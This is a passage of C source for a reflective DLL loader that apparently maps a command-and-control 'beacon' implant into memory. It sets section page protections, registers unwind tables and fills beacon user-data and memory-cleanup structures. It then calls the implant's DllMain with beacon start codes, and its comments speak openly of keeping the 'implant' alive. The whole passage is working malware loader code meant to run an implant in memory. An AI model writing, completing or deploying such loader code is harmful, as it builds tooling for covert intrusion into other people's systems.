    /* RW. VirtualProtect failure is non-fatal: continue.               */
    /* ---------------------------------------------------------------- */
    for (u32 i = 0; i < n_sections; i++) {
        const RDI_SECTION* s = &secs[i];
        u32 va = s->VirtualAddress;
        u32 vs = s->VirtualSize;
        if (va == 0 || vs == 0) continue;
        u32 ch = s->Characteristics;
        int is_exec = (ch & RDI_MEM_EXECUTE) != 0;
        int is_rd   = (ch & RDI_MEM_READ)    != 0;
        int is_wr   = (ch & RDI_MEM_WRITE)   != 0;
        u32 prot;
        if (is_exec) {
            prot = (is_rd || is_wr) ? ((is_wr) ? RDI_PAGE_EXECUTE_READWRITE
                                               : RDI_PAGE_EXECUTE_READ)
                                    : RDI_PAGE_EXECUTE_READ; /* exec-only -> RX */
        } else if (is_rd && is_wr) {
            prot = RDI_PAGE_READWRITE;
        } else if (is_rd) {
            prot = RDI_PAGE_READONLY;
        } else {
            continue;   /* no access flags: leave RW, do NOT PAGE_NOACCESS */
        }
        u64 start = (u64)va & ~(RDI_PAGE_4K - 1);
        u64 end   = ((u64)va + (u64)vs + (RDI_PAGE_4K - 1)) & ~(RDI_PAGE_4K - 1);
        if (end > (u64)size_of_image)
            end = ((u64)size_of_image + (RDI_PAGE_4K - 1)) & ~(RDI_PAGE_4K - 1);
        if (end <= start) continue;
        u32 old_prot = 0;
        pVirtualProtect((void*)(img + start), end - start, prot, &old_prot);
        /* on failure: continue - suboptimal permissions beat a dead implant */
    }

    /* ---------------------------------------------------------------- */
    /* Step 11: unwind table (optional). RUNTIME_FUNCTION is 12 bytes   */
    /* on x64; only if the Exception directory and RtlAddFunctionTable  */
    /* both exist.                                                      */
    /* ---------------------------------------------------------------- */
    if (exc_rva && exc_size && pRtlAddFunctionTable) {
        if ((u64)exc_rva + exc_size <= size_of_image)
            pRtlAddFunctionTable((void*)(img + exc_rva), exc_size / 12u, (u64)mem);
    }

    /* ---------------------------------------------------------------- */
    /* Step 12: USER_DATA - zeroed stack structs describing the image   */
    /* allocation, one region + per-section entries, METHOD_VIRTUALALLOC. */
    /* ---------------------------------------------------------------- */
    USER_DATA        ud;
    ALLOCATED_MEMORY am;
    {
        u8* p = (u8*)&ud;
        for (u32 i = 0; i < sizeof(ud); i++) p[i] = 0;
        p = (u8*)&am;
        for (u32 i = 0; i < sizeof(am); i++) p[i] = 0;
    }
    ud.version        = RDI_ES_VERSION;
    ud.syscalls       = (void*)0;
    ud.rtls           = (void*)0;
    ud.allocatedMemory = &am;

    ALLOCATED_MEMORY_REGION* region = &am.AllocatedMemoryRegions[0];
    region->Purpose       = PURPOSE_BEACON_MEMORY;
    region->AllocationBase = mem;
    region->RegionSize     = (u64)size_of_image;
    region->Type           = RDI_MEM_PRIVATE;
    region->DripLoadAllocationGranularity = 0;
    region->CleanupInformation.Cleanup = 1;
    region->CleanupInformation.AllocationMethod = METHOD_VIRTUALALLOC;

    /* Per-section labels + protections for the region we mapped. */
    u32 sec_slot = 0;
    for (u32 i = 0; i < n_sections && sec_slot < 8; i++) {
        const RDI_SECTION* s = &secs[i];
        if (s->VirtualAddress == 0 || s->VirtualSize == 0) continue;
        u32 ch = s->Characteristics;
        ALLOCATED_MEMORY_LABEL label;
        if (ch & RDI_MEM_EXECUTE)      label = LABEL_TEXT;
        else if (ch & RDI_MEM_WRITE)    label = LABEL_DATA;
        else if (ch & RDI_MEM_READ)     label = LABEL_RDATA;
        else                            label = LABEL_USER_DEFINED;
        u32 prot = RDI_PAGE_READWRITE;  /* allocation protection */
        if (ch & RDI_MEM_EXECUTE) prot = RDI_PAGE_EXECUTE_READ;
        else if (ch & RDI_MEM_WRITE)  prot = RDI_PAGE_READWRITE;
        else if (ch & RDI_MEM_READ)  prot = RDI_PAGE_READONLY;
        ALLOCATED_MEMORY_SECTION* ms = &region->Sections[sec_slot];
        ms->Label           = label;
        ms->BaseAddress     = (void*)(img + s->VirtualAddress);
        ms->VirtualSize     = (u64)s->VirtualSize;
        ms->CurrentProtect  = prot;
        ms->PreviousProtect = RDI_PAGE_READWRITE; /* pages were born RW */
        ms->MaskSection     = 0;
        ms->DripLoadPageSize = 0;
        sec_slot++;
    }

    /* ---------------------------------------------------------------- */
    /* Step 13: DllMain protocol. Entry = optional header AddressOfEntry */
    /* Point (the DLL is linked -nostdlib -e DllMain).                  */
    /*   (mem, DLL_BEACON_USER_DATA, &ud)                               */
    /*   (mem, DLL_PROCESS_ATTACH,    NULL)                             */
    /*   (mem, DLL_BEACON_START,      NULL)  <- blocks forever           */
    /* ---------------------------------------------------------------- */
    if (entry_rva == 0 || (u64)entry_rva + 16u > size_of_image) return;
    RDI_FN_DLLMAIN dllmain = (RDI_FN_DLLMAIN)(img + entry_rva);
    if (!dllmain) return;

    dllmain(mem, RDI_DLL_BEACON_USER_DATA, &ud);
    dllmain(mem, RDI_DLL_PROCESS_ATTACH,   (void*)0);
    dllmain(mem, RDI_DLL_BEACON_START,     (void*)0);

    /* If DllMain ever returns (e.g. a START handler that exits), return
     * cleanly to the stage-0 entry stub, which rets to the stock loader. */
    return;
}